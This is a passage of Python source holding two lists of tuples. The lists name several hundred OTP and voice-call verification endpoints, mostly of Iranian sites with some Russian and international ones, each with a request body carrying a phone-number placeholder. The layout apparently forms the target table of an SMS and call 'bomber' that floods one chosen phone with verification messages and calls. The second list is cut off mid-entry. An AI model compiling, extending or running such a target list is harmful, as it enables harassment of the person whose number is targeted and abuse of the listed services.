("DrNext","https://cyclops.drnext.ir/v1/patients/auth/send-verification-token","POST","json",{"source":"besina","mobile":"{phone_zero}"},False),
("Classino","https://student.classino.com/otp/v1/api/login","POST","json",{"mobile":"{phone_zero}"},False),
("Behtarino","https://bck.behtarino.com/api/v1/users/jwt_phone_verification/","POST","json",{"phone":"{phone_zero}"},False),
("Bit24","https://bit24.cash/auth/bit24/api/v3/auth/check-mobile","POST","json",{"mobile":"{phone_zero}","contry_code":"98"},False),
("Doctoreto","https://api.doctoreto.com/api/web/patient/v1/accounts/register","GET","params",{"mobile":"{phone}","country_id":205},False),
("Okala","https://api-react.okala.com/C/CustomerAccount/OTPRegister","POST","json",{"mobile":"{phone_zero}","deviceTypeCode":0,"confirmTerms":True,"notRobot":False},False),
("Beroozmart","https://api.beroozmart.com/api/pub/account/send-otp","POST","json",{"mobile":"{phone_zero}","sendViaSms":True},False),
("Itoll","https://app.itoll.com/api/v1/auth/login","POST","json",{"mobile":"{phone_zero}"},False),
("Pinket","https://pinket.com/api/cu/v2/phone-verification","POST","json",{"phoneNumber":"{phone_zero}"},False),
("Football360","https://football360.ir/api/auth/verify-phone/","POST","json",{"phone_number":"{phone_full}"},False),
("MrBilit","https://auth.mrbilit.com/api/login/exists/v2","GET","params",{"mobileOrEmail":"{phone_zero}","source":2,"sendTokenIfNot":"true"},False),
("HamrahMechanic","https://www.hamrah-mechanic.com/api/v1/membership/otp","POST","json",{"PhoneNumber":"{phone_zero}"},False),
("Lendo","https://api.lendo.ir/api/customer/auth/send-otp","POST","json",{"mobile":"{phone_zero}"},False),
("Fidibo","https://fidibo.com/user/login-by-sms","POST","form_str","mobile_number={phone}&country_code=ir",False),
("Khodro45","https://khodro45.com/api/v1/customers/otp/","POST","json",{"mobile":"{phone_zero}"},False),
("Pateh","https://api.pateh.com/api/v1/LoginOrRegister","POST","json",{"mobile":"{phone_zero}"},False),
("Ketabchi","https://ketabchi.com/api/v1/auth/requestVerificationCode","POST","json",{"auth":{"phoneNumber":"{phone_zero}"}},False),
("RayanErtebat","https://pay.rayanertebat.ir/api/User/Otp","POST","json",{"mobileNo":"{phone_zero}"},False),
("Bimito","https://bimito.com/api/vehicleorder/v2/app/auth/login-with-verify-code","POST","json",{"phoneNumber":"{phone_zero}","isResend":False},False),
("Pindo","https://api.pindo.ir/v1/user/login-register/","POST","json",{"phone":"{phone_zero}"},False),
("Delino","https://www.delino.com/user/register","POST","json",{"mobile":"{phone_zero}"},False),
("DelinoRest","https://restaurant.delino.com/user/register","POST","json",{"username":"{phone_zero}"},False),
("Zoodex","https://admin.zoodex.ir/api/v1/login/check","POST","json",{"mobile":"{phone_zero}"},False),
("Kukala","https://api.kukala.ir/api/user/Otp","POST","json",{"phoneNumber":"{phone_zero}"},False),
("Baskool","https://www.buskool.com/send_verification_code","POST","json",{"phone":"{phone_zero}"},False),
("3tex","https://3tex.io/api/1/users/validation/mobile","POST","json",{"receptorPhone":"{phone_zero}"},False),
("DeniizShop","https://deniizshop.com/api/v1/sessions/login_request","POST","json",{"mobile_number":"{phone_zero}"},False),
("Flightio","https://flightio.com/bff/Authentication/CheckUserKey","POST","json",{"userKey":"{phone_zero}"},False),
("AbanTether","https://abantether.com/users/register/phone/send/","POST","json",{"phoneNumber":"{phone_zero}"},False),
("Pooleno","https://api.pooleno.ir/v1/auth/check-mobile","POST","json",{"mobile":"{phone_zero}"},False),
("WideApp","https://agent.wide-app.ir/auth/token","POST","json",{"grant_type":"otp","client_id":"62b30c4af53e3b0cf100a4a0","phone":"{phone_zero}"},False),
("BitBarg","https://api.bitbarg.com/api/v1/authentication/registerOrLogin","POST","json",{"phone":"{phone_zero}"},False),
("BahramShop","https://api.bahramshop.ir/api/user/validate/username","POST","json",{"username":"{phone_zero}"},False),
("Chamedoon","https://chamedoon.com/api/v1/membership/guest/request_mobile_verification","POST","json",{"mobile":"{phone_zero}"},False),
("Kilid","https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL","POST","json",{"mobile":"{phone_zero}"},False),
("Otaghak","https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode","POST","json",{"userName":"{phone_zero}"},False),
("Shab","https://www.shab.ir/api/fa/sandbox/v_1_4/auth/enter-mobile","POST","json",{"mobile":"{phone_zero}"},False),
("Raybit","https://api.raybit.net:3111/api/v1/authentication/register/mobile","POST","json",{"mobile":"{phone_zero}"},False),
("FarviShop","https://farvi.shop/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("Namava","https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request","POST","json",{"UserName":"{phone_zero}"},False),
("a4baz","https://a4baz.com/api/web/login","POST","json",{"cellphone":"{phone_zero}"},False),
("AnarGift","https://api.anargift.com/api/people/auth","POST","json",{"user":"{phone_zero}"},False),
("Simkhan","https://www.simkhanapi.ir/api/users/registerV2","POST","json",{"mobileNumber":"{phone_zero}"},False),
("SibIrani","https://sandbox.sibirani.ir/api/v1/user/invite","POST","json",{"username":"{phone_zero}"},False),
("Sibbazar","https://sandbox.sibbazar.com/api/v1/user/invite","POST","json",{"username":"{phone_zero}"},False),
("HyperJan","https://shop.hyperjan.ir/api/users/manage","POST","json",{"mobile":"{phone_zero}"},False),
("Digikala","https://api.digikala.com/v1/user/authenticate/","POST","json",{"username":"{phone_zero}"},False),
("HiWord","https://hiword.ir/wp-json/otp-login/v1/login","POST","json",{"identifier":"{phone_zero}"},False),
("Tikban","https://tikban.com/Account/LoginAndRegister","POST","json",{"cellPhone":"{phone_zero}"},False),
("Dicardo","https://dicardo.com/main/sendsms","POST","json",{"phone":"{phone_zero}"},False),
("Khanoumi","https://www.khanoumi.com/accounts/sendotp","POST","json",{"mobile":"{phone_zero}"},False),
("RojaShop","https://rojashop.com/api/auth/sendOtp","POST","json",{"mobile":"{phone_zero}"},False),
("Dadpardaz","https://dadpardaz.com/advice/getLoginConfirmationCode","POST","json",{"mobile":"{phone_zero}"},False),
("Rokla","https://api.rokla.ir/api/request/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Pezeshket","https://api.pezeshket.com/core/v1/auth/requestCode","POST","json",{"mobileNumber":"{phone_zero}"},False),
("Virgool","https://virgool.io/api/v1.4/auth/verify","POST","json",{"method":"phone","identifier":"{phone_zero}"},False),
("Timcheh","https://api.timcheh.com/auth/otp/send","POST","json",{"mobile":"{phone_zero}"},False),
("Paklean","https://client.api.paklean.com/user/resendCode","POST","json",{"username":"{phone_zero}"},False),
("Daal","https://daal.co/api/authentication/login-register/method/phone-otp/user-role/customer/verify-request","POST","json",{"phone":"{phone_zero}"},False),
("Bimebazar","https://bimebazar.com/accounts/api/login_sec/","POST","json",{"username":"{phone_zero}"},False),
("SafarMarket","https://safarmarket.com/api/security/v2/user/otp","POST","json",{"phone":"{phone_zero}"},False),
("Shad","https://shadmessenger12.iranlms.ir/","POST","json",{"api_version":"3","method":"sendCode","data":{"phone_number":"098{phone}","send_type":"SMS"}},False),
("Emtiaz","https://web.emtiyaz.app/json/login","POST","form_str","send=1&cellphone={phone_zero}",False),
("Rubika","https://messengerg2c4.iranlms.ir/","POST","json",{"api_version":"3","method":"sendCode","data":{"phone_number":"{phone}","send_type":"SMS"}},False),
("Bama","https://bama.ir/signin-checkforcellnumber","POST","form_str","cellNumber={phone_zero}",False),
("SnappDoctor","https://core.snapp.doctor/Api/Common/v1/sendVerificationCode/{phone}/sms?cCode=+98","GET","none",{},False),
("Bitpin","https://api.bitpin.ir/v1/usr/sub_phone/","POST","json",{"phone":"{phone_zero}"},False),
("Achareh","https://api.achareh.co/v2/accounts/login/","POST","json",{"phone":"98{phone}"},False),
("Zigap","https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp","POST","json",{"phoneNumber":"{phone_full}"},False),
("Mootanroo","https://api.mootanroo.com/api/v3/auth/send-otp","POST","json",{"PhoneNumber":"{phone_zero}"},False),
("Tebinja","https://www.tebinja.com/api/v1/users","POST","json",{"username":"{phone_zero}"},False),
("Dosma","https://app.dosma.ir/api/v1/account/send-otp/","POST","json",{"mobile":"{phone_zero}"},False),
("Pubisha","https://www.pubisha.com/login/checkCustomerActivation","POST","form_str","mobile={phone_zero}",False),
("Wisgoon","https://gateway.wisgoon.com/api/v1/auth/login/","POST","json",{"phone":"{phone_zero}"},False),
("Tagmond","https://tagmond.com/phone_number","POST","form_str","phone_number={phone_zero}",False),
("Olgoo","https://www.olgoobooks.ir/sn/userRegistration/","POST","form",{"contactInfo[mobile]":"{phone_zero}"},False),
("PakhshShop","https://www.pakhsh.shop/wp-admin/admin-ajax.php","POST","form_str","action=digits_check_mob&mobileNo={phone_zero}",False),
("Didnegar","https://www.didnegar.com/wp-admin/admin-ajax.php","POST","form_str","action=digits_check_mob&mobileNo={phone}",False),
("See5","https://crm.see5.net/api_ajax/sendotp.php","POST","form",{"mobile":"{phone_zero}","action":"sendsms"},False),
("DrSaina","https://www.drsaina.com/RegisterLogin","POST","form_str","PhoneNumber={phone_zero}",False),
("Limome","https://my.limoome.com/api/auth/login/otp","POST","form",{"mobileNumber":"{phone}","country":"1"},False),
("Devsloop","https://i.devslop.app/app/ifollow/api/otp.php","POST","form_str","number={phone_zero}&state=number",False),
("Ghasedak24","https://ghasedak24.com/user/ajax_register","POST","form",{"username":"{phone_zero}"},False),
("Iranketab","https://www.iranketab.ir/account/register","POST","form",{"UserName":"{phone_zero}"},False),
("Takfarsh","https://takfarsh.com/wp-content/themes/bakala/template-parts/send.php","POST","form",{"phone_email":"{phone_zero}"},False),
("Iranicard","https://api.iranicard.ir/api/v1/register","POST","form",{"mobile":"{phone_zero}"},False),
("PubgSell","https://pubg-sell.ir/loginuser?username={phone_zero}","GET","none",{},False),
("Tj8","https://tj8.ir/auth/register","POST","form",{"mobile":"{phone_zero}"},False),
("Mashinbank","https://mashinbank.com/api2/users/check","POST","form",{"mobileNumber":"{phone_zero}"},False),
("Cinematicket","https://cinematicket.org/api/v1/users/signup","POST","json",{"phone_number":"{phone_zero}"},False),
("Kafegheymat","https://kafegheymat.com/shop/getLoginSms","POST","form",{"phone":"{phone_zero}"},False),
("Opco","https://shop.opco.co.ir/index.php?route=extension/module/login_verify/update_register_code","POST","form",{"telephone":"{phone_zero}"},False),
("Melix","https://melix.shop/site/api/v1/user/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Safiran","https://safiran.shop/login","POST","json",{"mobile":"{phone_zero}"},False),
("Pirankalaco","https://pirankalaco.ir/shop/SendPhone.php","POST","form_str","phone={phone_zero}",False),
("Tnovin","http://shop.tnovin.com/login","POST","form_str","phone={phone_zero}",False),
("Dastakht","https://dastkhat-isad.ir/api/v1/user/store","POST","json",{"mobile":"{phone}","countryCode":98,"device_os":2},False),
("Hamlex","https://hamlex.ir/register.php","POST","form_str","phoneNumber={phone_zero}&register=",False),
("Irwco","https://irwco.ir/register","POST","form_str","mobile={phone_zero}",False),
("Moshaveran724","https://moshaveran724.ir/m/pms.php","POST","form_str","againkey={phone_zero}&cache=false",False),
("Sibbank","https://api.sibbank.ir/v1/auth/login","POST","json",{"phone_number":"{phone_zero}"},False),
("Steelalborz","https://steelalborz.com/wp-admin/admin-ajax.php","POST","form_str","action=digits_check_mob&mobileNo={phone_zero}",False),
("Arshian","https://api.arshiyan.com/send_code","POST","json",{"country_code":"98","phone_number":"{phone}"},False),
("Topnoor","https://backend.topnoor.ir/web/v1/user/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Alinance","https://api.alinance.com/user/register/mobile/send/","POST","json",{"phone_number":"{phone_zero}"},False),
("AlopeykSafir","https://api.alopeyk.com/safir-service/api/v1/login","POST","json",{"phone":"{phone_zero}"},False),
("Chaymarket","https://www.chaymarket.com/wp-admin/admin-ajax.php","POST","form_str","action=digits_check_mob&mobileNo={phone_zero}",False),
("Ehteraman","https://api.ehteraman.com/api/request/otp","POST","json",{"mobile":"{phone_zero}"},False),
("MCIShop","https://api-ebcom.mci.ir/services/auth/v1.0/otp","POST","json",{"msisdn":"{phone}"},False),
("Hamrahbours","https://api.hbbs.ir/authentication/SendCode","POST","json",{"MobileNumber":"{phone_zero}"},False),
("Homtick","https://auth.homtick.com/api/V1/User/GetVerifyCode","POST","json",{"mobileOrEmail":"{phone_zero}"},False),
("Iranamlaak","https://api.iranamlaak.net/authenticate/send/otp/to/mobile/via/sms","POST","json",{"AgencyMobile":"{phone_zero}"},False),
("Karchidari","https://api.kcd.app/api/v1/auth/login","POST","json",{"mobile":"{phone_zero}"},False),
("Mazoo","https://mazoocandle.ir/login","POST","json",{"phone":"{phone}"},False),
("Paymishe","https://api.paymishe.com/api/v1/otp/registerOrLogin","POST","json",{"mobile":"{phone_zero}"},False),
("Podro","https://api.pod.ir/api/v1/otp/registerOrLogin","POST","json",{"mobile":"{phone_zero}"},False),
("Rayshomar","https://api.rayshomar.ir/api/Register/RegistrMobile","POST","form_str","MobileNumber={phone_zero}",False),
("Amoomilad","https://amoomilad.demo-hoonammaharat.ir/api/v1.0/Account/Sendcode","POST","json",{"PhoneNumber":"{phone_zero}"},False),
("Bitex24","https://bitex24.com/api/v1/auth/sendSms?mobile={phone_zero}&dial_code=0","GET","none",{},False),
("Candoosms","https://www.candoosms.com/wp-admin/admin-ajax.php","POST","form_str","action=send_sms&phone={phone_zero}",False),
("Offch","https://api.offch.com/auth/otp","POST","json",{"username":"{phone_zero}"},False),
("Sabziman","https://sabziman.com/wp-admin/admin-ajax.php","POST","form_str","action=newphoneexist&phonenumber={phone_zero}",False),
("Tajtehran","https://tajtehran.com/RegisterRequest","POST","form_str","mobile={phone_zero}&password=mamad1234",False),
("Janebi","https://janebi.com/signin?do","POST","form",{"resend":"{phone_zero}"},False),
("4hair","https://4hair.ir/user/login.php","POST","form",{"num":"{phone_zero}","ok":""},False),
("iGame","https://igame.ir/api/play/otp/send","POST","json",{"phone":"{phone_zero}"},False),
("TWsms","https://twsms.ir/client/register.php","POST","form",{"mobile":"{phone_zero}","agree":"agree","sendsms":"1"},False),
("BaradaranToy","https://baradarantoy.ir/send_confirm_sms_ajax.php","POST","form",{"user_tel":"{phone_zero}"},False),
("KavirMotor","https://kavirmotor.com/sms/send","POST","json",{"phoneNumber":"{phone_zero}"},False),
("Chechilas","https://chechilas.com/user/login","POST","form",{"mob":"{phone_zero}"},False),
("Searchii","https://searchii.ir/controler/phone_otp.php","POST","form",{"mobile_number":"{phone_zero}","action":"send_otp","login":"user"},False),
("Badparak","https://badparak.com/register/request_verification_code","POST","json",{"mobile":"{phone_zero}"},False),
("HermesKala","https://hermeskala.com/login/send_vcode","POST","json",{"mobile_number":"{phone_zero}"},False),
("ElinorBoutique","https://api.elinorboutique.com/v1/customer/register-login","POST","json",{"mobile":"{phone_zero}"},False),
("AtlasMode","https://api.atlasmode.ir/v1/customer/register-login?version=new2","POST","json",{"mobile":"{phone_zero}"},False),
("PooshakShoniz","https://api.pooshakshoniz.com/v1/customer/register-login?version=new1","POST","json",{"mobile":"{phone_zero}"},False),
("Ubike","https://ubike.ir/index.php?route=extension/module/websky_otp/send_code","POST","form",{"telephone":"{phone_zero}"},False),
("Benedito","https://api.benedito.ir/v1/customer/register-login?version=new1","POST","json",{"mobile":"{phone_zero}"},False),
("Rubeston","https://www.rubeston.com/api/customers/login-register","POST","json",{"mobile":"{phone_zero}","step":"1"},False),
("PrimaShop","https://primashop.ir/index.php?route=extension/module/websky_otp/send_code","POST","form",{"telephone":"{phone_zero}"},False),
("PayaGym","https://payagym.com/wp-admin/admin-ajax.php","POST","form",{"mobile":"{phone_zero}","action":"kerasno_proform_register_inline_send"},False),
("Bartarinha","https://bartarinha.com/Advertisement/Users/RequestLoginMobile","POST","form",{"mobileNo":"{phone_zero}"},False),
("ManoShahr","https://manoshahr.ir/jq.php","POST","form",{"mobile":"{phone_zero}","class_name":"public_login","function_name":"sendCode"},False),
("NalinoCo","https://www.nalinoco.com/api/customers/login-register","POST","json",{"mobile":"{phone_zero}","step":"1"},False),
("Hiss","https://hiss.ir/wp-admin/admin-ajax.php","POST","form",{"phone_email":"{phone_zero}","action":"bakala_send_code"},False),
("TahrirOnline","https://tahrir-online.ir/wp-admin/admin-ajax.php","POST","form",{"phone":"{phone_full}","action":"mobix_send_otp_code"},False),
("MartDay","https://martday.ir/api/customer/member/register/","POST","form",{"email":"{phone_zero}","accept_term":"on"},False),
("Paaakar","https://api.paaakar.com/v1/customer/register-login?version=new1","POST","json",{"mobile":"{phone_zero}"},False),
("ElectraStore","https://electrastore.ir/index.php?route=extension/module/websky_otp/send_code","POST","form",{"telephone":"{phone_zero}"},False),
("AtrinElec","https://www.atrinelec.com/ajax/SendSmsVerfiyCode","POST","form",{"mobile":"{phone_zero}"},False),
("KetabWeb","https://ketabweb.com/login/?usernameCheck=1","POST","form",{"username":"{phone_zero}"},False),
("Dastaneman","https://dastaneman.com/User/SendCode","POST","form",{"mobile":"0098{phone}"},False),
("80w","https://80w.ir/wp-admin/admin-ajax.php","POST","form",{"login":"{phone_zero}","action":"logini_first"},False),
("NoavarPub","https://noavarpub.com/logins/login.php","POST","form",{"phone":"{phone_zero}","submit":"123"},False),
("HovalVakil","https://api.hovalvakil.com/api/User/SendConfirmCode?userName={phone}","GET","none",{},False),
("DigiGhate","https://api.digighate.com/v2/public/code?phone={phone}","GET","none",{},False),
("AzarbadBook","https://azarbadbook.ir/ajax/login_j_ajax_ver/","POST","form",{"phone":"{phone}"},False),
("KanoonBook","https://www.kanoonbook.ir/store/customer_otp","POST","form",{"customer_username":"{phone}","task":"customer_phone"},False),
("CheshmandazKetab","https://www.cheshmandazketab.ir/Register","POST","form",{"phone":"{phone_zero}","login":"1"},False),
("Ketab.ir","https://sso-service.ketab.ir/api/v2/signup/otp?Mobile={phone_zero}&OtpSmsType=1","GET","none",{},False),
("SnappShop","https://apix.snappshop.co/auth/v1/pre-login","POST","json",{"mobile":"{phone_zero}"},False),
("Ketabium","https://www.ketabium.com/login-register","POST","form",{"username":"{phone_zero}"},False),
("RiraBook","https://rirabook.com/loginAth","POST","form",{"mobile1":"{phone_zero}","loginbt1":""},False),
("PashikShoes","https://api.pashikshoes.com/v1/customer/register-login","POST","json",{"mobile":"{phone_zero}"},False),
("ShimaShoes","https://shimashoes.com/api/customer/member/register/","POST","form",{"email":"{phone_zero}"},False),
("TamimPishro","https://www.tamimpishro.com/site/api/v1/user/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Fafait","https://api2.fafait.net/oauth/check-user","POST","json",{"id":"{phone_zero}"},False),
("Telewebion","https://gateway.telewebion.com/shenaseh/api/v2/auth/step-one","POST","json",{"code":"98","phone":"{phone}","smsStatus":"default"},False),
("Caropex","https://caropex.com/api/v1/user/login","POST","json",{"mobile":"{phone_zero}"},False),
("NovinMedical","https://novinmedical.com/wp-admin/admin-ajax.php","POST","form",{"action":"stm_login_register","type":"mobile","input":"{phone_zero}"},False),
("HamrahSport","https://hamrahsport.com/send-otp","POST","form",{"cell":"{phone}","send_otp":"1"},False),
("Dalfak","https://www.dalfak.com/api/auth/sendVerificationCode","POST","json",{"type":1,"value":"{phone_zero}"},False),
("MelliShoes","https://mellishoes.ir/wp-admin/admin-ajax.php","POST","form",{"action":"websima_auth_account_detection","mobile":"{phone_zero}"},False),
("SetShoe","https://setshoe.ir/wp-admin/admin-ajax.php","POST","form",{"action":"stm_login_register","type":"mobile","input":"{phone_zero}"},False),
("MaxBax","https://maxbax.com/wp-admin/admin-ajax.php","POST","form",{"action":"bakala_send_code","phone_email":"{phone_zero}"},False),
("ParkBag","https://parkbag.com/fa/Account/RegisterOrLoginByMobileNumber","POST","form",{"MobaileNumber":"{phone}"},False),
("TelKetab","https://telketab.com/opt_field/check_secret","POST","form",{"identity":"{phone_zero}"},False),
("AdinehBook","https://www.adinehbook.com/gp/flex/sign-in.html","POST","form",{"action":"sign","phone_cell_or_email":"{phone_zero}"},False),
("GitaMehr","https://gitamehr.ir/wp-admin/admin-ajax.php","POST","form",{"action":"stm_login_register","type":"mobile","input":"{phone_zero}"},False),
("SunnyBook","https://sunnybook.ir/Home/RegisterUser","POST","form",{"mobile":"{phone}"},False),
("Mahouney","https://mahouney.com/fa/Account/RegisterOrLoginByMobileNumber","POST","form",{"MobaileNumber":"{phone_zero}"},False),
("MyRoz","https://myroz.ir/wp-admin/admin-ajax.php","POST","form",{"action":"stm_login_register","type":"mobile","input":"{phone_zero}"},False),
("Meidane","https://meidane.com/accounts/login","POST","form",{"mobile":"{phone}"},False),
("iCkala","https://ickala.com/","POST","form",{"controller":"SendSMS","fc":"module","module":"loginbymobile","SubmitSmsSend":"1","ajax":"true","otp_mobile_num":"{phone_zero}"},False),
("ElecMarket","https://elecmarket.ir/wp-admin/admin-ajax.php","POST","form",{"action":"stm_login_register","type":"mobile","input":"{phone_zero}"},False),
("TechSiro","https://techsiro.com/send-otp","POST","json",{"mobile":"{phone_zero}"},False),
("NovinParse","https://novinparse.com/Page/PageAction.aspx","POST","form",{"Action":"SendVerifyCode","mobile":"{phone_zero}"},False),
("TitoMarket","https://titomarket.com/index.php?route=account/login_verify/verify","POST","form",{"telephone":"{phone_zero}"},False),
("NikanBike","https://nikanbike.com/","POST","form",{"controller":"authentication","fc":"module","module":"iverify","phone_mobile":"{phone_zero}","SubmitCheck":""},False),
("Account724","https://account724.com/wp-admin/admin-ajax.php","POST","form",{"action":"stm_login_register","type":"mobile","input":"{phone_zero}"},False),
("Eaccount","https://eaccount.ir/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("QueenAccessories","https://queenaccessories.ir/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("RastarAccessory","https://rastaraccessory.ir/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("VinaAccessory","https://vinaaccessory.com/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("ChortkehShop","https://chortkehshop.ir/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("PiinkStore","https://piinkstore.ir/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("DreamlandShop","https://dreamlandshop.ir/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("MyDigiPay","https://app.mydigipay.com/digipay/api/users/send-sms","POST","json",{"cellNumber":"{phone_zero}"},False),
("FoodCenter","https://www.foodcenter.ir/account/sabtmobile","POST","form_str","mobile={phone_zero}",False),
("MoboGift","https://mobogift.com/signin","POST","json",{"username":"{phone_zero}"},False),
("IranTic","https://www.irantic.com/api/login/request","POST","json",{"mobile":"{phone_zero}"},False),
("Dadhesab","https://api.dadhesab.ir/user/entry","POST","json",{"username":"{phone_zero}"},False),
("RefahTea","https://refahtea.ir/wp-admin/admin-ajax.php","POST","form",{"mobile":"{phone_zero}"},False),
("MamiFood","https://mamifood.org/Registration.aspx/SendValidationCode","POST","json",{"Phone":"{phone}"},False),
("WatchOnline","https://api.watchonline.shop/api/v1/otp/request","POST","json",{"mobile":"{phone_zero}"},False),
("VK","https://api.vk.com/method/auth.sendCode","POST","form",{"phone":"{phone_full}","v":"5.199"},False),
("OK","https://ok.ru/api/auth/sendCode","POST","json",{"phone":"{phone_full}"},False),
("Yandex","https://passport.yandex.com/api/registration/sms","POST","json",{"phone":"{phone_full}"},False),
("Wildberries","https://auth.wildberries.ru/api/v2/auth/send-code","POST","json",{"phone":"{phone_full}"},False),
("Avito","https://www.avito.ru/api/auth/phone","POST","json",{"phone":"{phone_full}"},False),
("MailRu","https://account.mail.ru/api/v1/auth/send_code","POST","json",{"phone":"{phone_full}"},False),
("Rutube","https://rutube.ru/api/auth/send_code","POST","json",{"phone":"{phone_full}"},False),
("Lamoda","https://www.lamoda.ru/api/v1/auth/send-code","POST","json",{"phone":"{phone_full}"},False),
("Drom","https://auto.drom.ru/api/auth/sms","POST","json",{"phone":"{phone_full}"},False),
("Telegram","https://my.telegram.org/auth/send_password","POST","form",{"phone":"{phone_full}"},False),
("Uber","https://login.uber.com/api/v2/signup/phone-verification","POST","json",{"phone_number":"{phone_full}","method":"sms"},False),
]

CALL_RAW = [
("Snapp(Call)","https://app.snapp.taxi/api/api-passenger-oauth/v2/otp/call","POST","json",{"cellphone":"{phone_full}"}),
("SnappV3(Call)","https://app.snapp.taxi/api/api-passenger-oauth/v3/call-otp","POST","json",{"cellphone":"{phone}"}),
("Tap30(Call)","https://tap33.me/api/v2/user/call","POST","json",{"credential":{"phoneNumber":"{phone_zero}","role":"PASSENGER"},"method":"voice"}),
("Tapsi(Call)","https://api.tapsi.ir/api/v2.2/user/voice","POST","json",{"phoneNumber":"{phone_zero}","role":"PASSENGER"}),
("TapsiDrv(Call)","https://api.tapsi.ir/api/v2.2/user/voice/driver","POST","json",{"phoneNumber":"{phone_zero}","role":"DRIVER"}),
("Divar(Call)","https://api.divar.ir/v5/auth/call-otp","POST","json",{"phone":"{phone}"}),
("SnappFood(Call)","https://snappfood.ir/mobile/v2/user/call-otp","POST","json",{"cellphone":"{phone_zero}"}),
("Alibaba(Call)","https://ws.alibaba.ir/api/v3/account/mobile/call-otp","POST","json",{"phoneNumber":"{phone_zero}"}),
("Gap(Call)","https://core.gap.im/v1/user/resendCode.json","GET","params",{"mobile":"{phone_full}","type":"IVR"}),
("GapFilm(Call)","https://core.gapfilm.ir/api/v3.1/Account/CallLogin","POST","json",{"Username":"{phone}","Type":3}),
("Sheypoor(Call)","https://www.sheypoor.com/api/v10.0.0/auth/call","POST","form",{"username":"{phone_zero}"}),
("Azki(Call)","https://www.azki.com/api/vehicleorder/api/customer/register/login-with-vocal-verification-code","GET","params",{"phoneNumber":"{phone_zero}"}),
("Bimito(Call)","https://bimito.com/api/core/app/user/send-voice-otp","POST","json",{"phoneNumber":"{phone_zero}"}),
("DrDr(Call)","https://drdr.ir/api/registerEnrollment/sendVoiceCode","POST","params",{"phoneNumber":"{phone_full}","userType":"PATIENT"}),
("MrBilit(Call)","https://auth.mrbilit.com/api/Token/send/byCall","GET","params",{"mobile":"{phone_zero}"}),
("MrBilitV2(Call)","https://auth.mrbilit.com/api/v2/Token/sendVoice","POST","json",{"mobile":"{phone_zero}","source":2}),
("NovinBook(Call)","https://novinbook.com/index.php","POST","form",{"route":"account/phone","phone":"{phone_zero}","call":"yes"}),
("Paklean(Call)","https://client.api.paklean.com/user/resendVoiceCode","POST","json",{"username":"{phone_zero}"}),
("Ragham(Call)","https://web.raghamapp.com/api/users/code/voice","POST","json",{"phone":"{phone_full}"}),
("Trip(Call)","https://gateway.trip.ir/api/Totp/voice","POST","json",{"PhoneNumber":"{phone_zero}"}),
("TripV1(Call)","https://gateway.trip.ir/api/Totp","POST","json",{"PhoneNumber":"{phone_zero}"}),
("Achareh(Call)","https://api.achareh.co/v2/accounts/login/voice","POST","json",{"phone":"98{phone}"}),
("Zigap(Call)","https://zigap.smilinno-dev.com/api/v1.6/authenticate/sendotp/voice","POST","json",{"phoneNumber":"{phone_full}"}),
("Mootanroo(Call)","https://api.mootanroo.com/api/v3/auth/send-voice-otp","POST","json",{"PhoneNumber":"{phone_zero}"}),
("Tebinja(Call)","https://www.tebinja.com/api/v1/users/voice-otp","POST","json",{"username":"{phone_zero}"}),
("Dosma(Call)","https://app.dosma.ir/api/v1/account/send-voice-otp","POST","json",{"mobile":"{phone_zero}"}),
("Wisgoon(Call)","https://gateway.wisgoon.com/api/v1/auth/voice-login","POST","json",{"phone":"{phone_zero}"}),
("Tagmond(Call)","https://tagmond.com/call_verification","POST","form_str","phone_number={phone_zero}"),
("Didnegar(Call)","https://www.didnegar.com/wp-admin/admin-ajax.php","POST","form_str","action=digits_check_mob&mobileNo={phone}&digits_otp_method=voice"),
("DrSaina(Call)","https://www.drsaina.com/RegisterLogin/Call","POST","form_str","PhoneNumber={phone_zero}&callType=voice"),
("Limome(Call)","https://my.limoome.com/api/auth/login/voice-otp","POST","form",{"mobileNumber":"{phone}","country":"1","type":"voice"}),
("Ghasedak24(Call)","https://ghasedak24.com/user/ajax_voice_register","POST","form",{"username":"{phone_zero}"}),
("Iranicard(Call)","https://api.iranicard.ir/api/v1/register/voice","POST","form",{"mobile":"{phone_zero}"}),
("Mashinbank(Call)","https://mashinbank.com/api2/users/voice-check","POST","form",{"mobileNumber":"{phone_zero}"}),
("Cinematicket(Call)","https://cinematicket.org/api/v1/users/signup/voice","POST","json",{"phone_number":"{phone_zero}"}),
("Melix(Call)","https://melix.shop/site/api/v1/user/otp/voice","POST","json",{"mobile":"{phone_zero}"}),
("Dastakht(Call)","https://dastkhat-isad.ir/api/v1/user/voice-store","POST","json",{"mobile":"{phone}","countryCode":98,"device_os":2}),
("Sibbank(Call)","https://api.sibbank.ir/v1/auth/login/voice","POST","json",{"phone_number":"{phone_zero}"}),
("Topnoor(Call)","https://backend.topnoor.ir/web/v1/user/otp/voice","POST","json",{"mobile":"{phone_zero}"}),
("Alinance(Call)","https://api.alinance.com/user/register/mobile/send/voice","POST","json",{"phone_number":"{phone_zero}"}),
("Ehteraman(Call)","https://api.ehteraman.com/api/request/voice-otp","POST","json",{"mobile":"{phone_zero}"}),
("Hamrahbours(Call)","https://api.hbbs.ir/authentication/SendVoiceCode","POST","json",{"MobileNumber":"{phone_zero}"}),
("Homtick(Call)","https://auth.homtick.com/api/V1/User/GetVoiceVerifyCode","POST","json",{"mobileOrEmail":"{phone_zero}"}),
("Iranamlaak(Call)","https://api.iranamlaak.net/authenticate/send/voice/otp","POST","json",{"AgencyMobile":"{phone_zero}"}),
("Karchidari(Call)","https://api.kcd.app/api/v1/auth/login/voice","POST","json",{"mobile":"{phone_zero}"}),
